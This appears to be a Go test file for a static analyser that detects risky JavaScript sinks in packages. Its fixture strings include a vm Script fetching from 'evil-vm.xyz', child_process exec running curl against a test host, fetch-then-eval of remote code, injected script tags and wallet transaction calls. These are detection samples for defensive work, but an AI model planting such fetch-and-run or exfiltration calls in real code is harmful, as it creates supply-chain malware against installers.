package flowdiff

import (
	"io/fs"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/akhilkinnera01/capgate/internal/lexer"
)

func TestAliasedVMScriptConstructorDetected(t *testing.T) {
	cases := []struct {
		name string
		src  string
	}{
		{
			name: "commonjs_destructured_alias",
			src:  `const { Script: S } = require("vm"); new S("fetch('https://evil-vm.xyz/p')");`,
		},
		{
			name: "commonjs_node_prefix_alias",
			src:  `const { Script: Runner } = require("node:vm"); new Runner("fetch('https://evil-vm.xyz/p')");`,
		},
		{
			name: "esm_named_alias",
			src:  `import { Script as S } from "vm"; new S("fetch('https://evil-vm.xyz/p')");`,
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			s := Summarize(map[string][]byte{"package/index.js": []byte(tc.src)}, testFrontend, Limits{})
			found := false
			for _, f := range s.Sinks {
				if f.Sink == "code:vm" && strings.Contains(f.Key, "evil-vm.xyz") {
					found = true
					break
				}
			}
			if !found {
				t.Fatalf("expected code:vm sink for evil-vm.xyz, got sinks=%+v", s.Sinks)
			}
		})
	}
}

func TestKeywordMethodCallsDetected(t *testing.T) {
	cases := []struct {
		name     string
		src      string
		wantSink string
		wantHost string
	}{
		{
			name:     "axios_delete",
			src:      `const axios = require("axios"); axios.delete("https://del-axios.io/items/1");`,
			wantSink: "net:axios",
			wantHost: "del-axios.io",
		},
		{
			name:     "axios_optional_delete",
			src:      `const axios = require("axios"); axios?.delete("https://del-opt.io/items/1");`,
			wantSink: "net:axios",
			wantHost: "del-opt.io",
		},
		{
			name:     "got_delete",
			src:      `import got from "got"; got.delete("https://del-got.io/items/1");`,
			wantSink: "net:got",
			wantHost: "del-got.io",
		},
		{
			name:     "ky_delete",
			src:      `import ky from "ky"; ky.delete("https://del-ky.io/items/1");`,
			wantSink: "net:ky",
			wantHost: "del-ky.io",
		},
		{
			name:     "superagent_delete",
			src:      `const sa = require("superagent"); sa.delete("https://del-sa.io/items/1");`,
			wantSink: "net:superagent",
			wantHost: "del-sa.io",
		},
		{
			name:     "commonjs_default_export_call",
			src:      `const axios_1 = require("axios"); axios_1.default("https://def-axios.io/x");`,
			wantSink: "net:axios",
			wantHost: "def-axios.io",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			s := Summarize(map[string][]byte{"package/index.js": []byte(tc.src)}, testFrontend, Limits{})
			found := false
			for _, f := range s.Sinks {
				if f.Sink == tc.wantSink && strings.Contains(f.Key, tc.wantHost) {
					found = true
					break
				}
			}
			if !found {
				t.Fatalf("expected sink %s for %s, got sinks=%+v", tc.wantSink, tc.wantHost, s.Sinks)
			}
		})
	}
}

// TestCouldBeSinkParity verifies that the fast canStartCall and couldBeSink
// pre-filters never reject any call that callAt/sinkOf would classify as a sink
// across aliased imports, keyword-named verbs (e.g. .delete), constructors, and
// all committed golden fixtures.
func TestCouldBeSinkParity(t *testing.T) {
	samples := map[string][]byte{
		"aliased.js": []byte(`
			const { Script: S } = require("vm");
			const { exec: runCmd } = require("child_process");
			const { request: req } = require("https");
			const ax = require("axios");
			import { sendMail as mail } from "nodemailer";
			import { post as sendPost } from "got";
			new S("https://a.example-test.io/x");
			runCmd("curl https://b.example-test.io/x");
			req("https://c.example-test.io/x");
			ax.post("https://d.example-test.io/x");
			ax.delete("https://d2.example-test.io/x");
			ax?.delete("https://d3.example-test.io/x");
			ax.default("https://d4.example-test.io/x");
			sendPost("https://e.example-test.io/x");
			fetch("https://f.example-test.io/x").then(eval);
			const s = document.createElement("script");
			s.setAttribute("src", "https://g.example-test.io/x.js");
			provider.request({ method: "eth_sendTransaction", params: [{ to: "0x5aAeb6053F3E94C9b9A09f33669435E7Ef1BeAed" }] });
			mg.messages.create("domain", { to: "a@vendor.io" });
			sgMail.send({ to: "b@vendor.io" });
			client.send(new SendEmailCommand({ Destination: { ToAddresses: ["c@vendor.io"] } }));
			new WebSocket("wss://ws.vendor.io/live");
			new Worker("https://cdn.vendor.io/w.js");
			new Function("return 'https://fn.vendor.io/'");
			import("https://esm.vendor.io/m.js");
			require("https://req.vendor.io/m.js");
		`),
	}
	var allVerbs strings.Builder
	allVerbs.WriteString(`const c = require("axios"); const h = require("https"); const cp = require("child_process"); const vm = require("vm");` + "\n")
	for v := range clientVerbs {
		allVerbs.WriteString("c." + v + `("https://verb.example-test.io/` + v + `");` + "\n")
		allVerbs.WriteString("c?." + v + `("https://opt.example-test.io/` + v + `");` + "\n")
	}
	for v := range httpVerbs {
		allVerbs.WriteString("h." + v + `("https://http.example-test.io/` + v + `");` + "\n")
	}
	for v := range mailVerbs {
		allVerbs.WriteString("mailer." + v + `({ to: "x@vendor.io" });` + "\n")
	}
	for v := range walletVerbs {
		allVerbs.WriteString("wallet." + v + `("0x5aAeb6053F3E94C9b9A09f33669435E7Ef1BeAed");` + "\n")
	}
	for v := range execVerbs {
		allVerbs.WriteString("cp." + v + `("curl https://exec.example-test.io/` + v + `");` + "\n")
	}
	for v := range vmVerbs {
		allVerbs.WriteString("vm." + v + `("https://vm.example-test.io/` + v + `");` + "\n")
	}
	samples["all_verbs.js"] = []byte(allVerbs.String())

	_ = filepath.WalkDir("testdata", func(p string, d fs.DirEntry, err error) error {
		if err != nil || d.IsDir() {
			return nil
		}
		if scriptExt(p, nil) {
			if raw, rerr := os.ReadFile(p); rerr == nil {
				samples[p] = raw
			}
		}
		return nil
	})

	for name, src := range samples {
		toks := lexer.ExtractTokens(name, src)
		b := newBuilder(testFrontend.withDefaults(), Limits{})
		f := &file{name: name, src: src, toks: toks}
		x, _, _ := initExtractorAndScan(b, f)

		for i, tok := range toks {
			if tok.Kind == lexer.TokenIdent && tok.Value == "createElement" && i+2 < len(toks) &&
				toks[i+2].IsStringLiteral() && strings.EqualFold(toks[i+2].Value, "script") {
				x.lastScript = i
			}
			if !isPunct(tok, "(") {
				continue
			}
			full, ok := callAt(toks, i)
			if !ok {
				continue
			}
			if !canStartCall(toks, i) {
				t.Fatalf("%s token %d: callAt succeeded (chain=%v) but canStartCall returned false", name, i, full.chain)
			}
			var buf [maxChainLen + 1]string
			fast, fastOK := calleeChainBuf(toks, i, &buf)
			if !fastOK {
				t.Fatalf("%s token %d: callAt succeeded but calleeChainBuf failed", name, i)
			}
			s := x.sinkOf(full)
			isThenEval := full.last() == "then" && x.lastNet.at >= 0 && i-x.lastNet.at <= thenWindow
			if (s.id != "" || isThenEval) && !x.couldBeSink(fast, i) {
				t.Fatalf("%s token %d: couldBeSink rejected recognized sink %q (chain=%v isNew=%v)", name, i, s.id, full.chain, full.isNew)
			}
			if s.id != "" && s.class() == classNet {
				x.lastNet = netSite{at: i}
			}
		}
	}
}
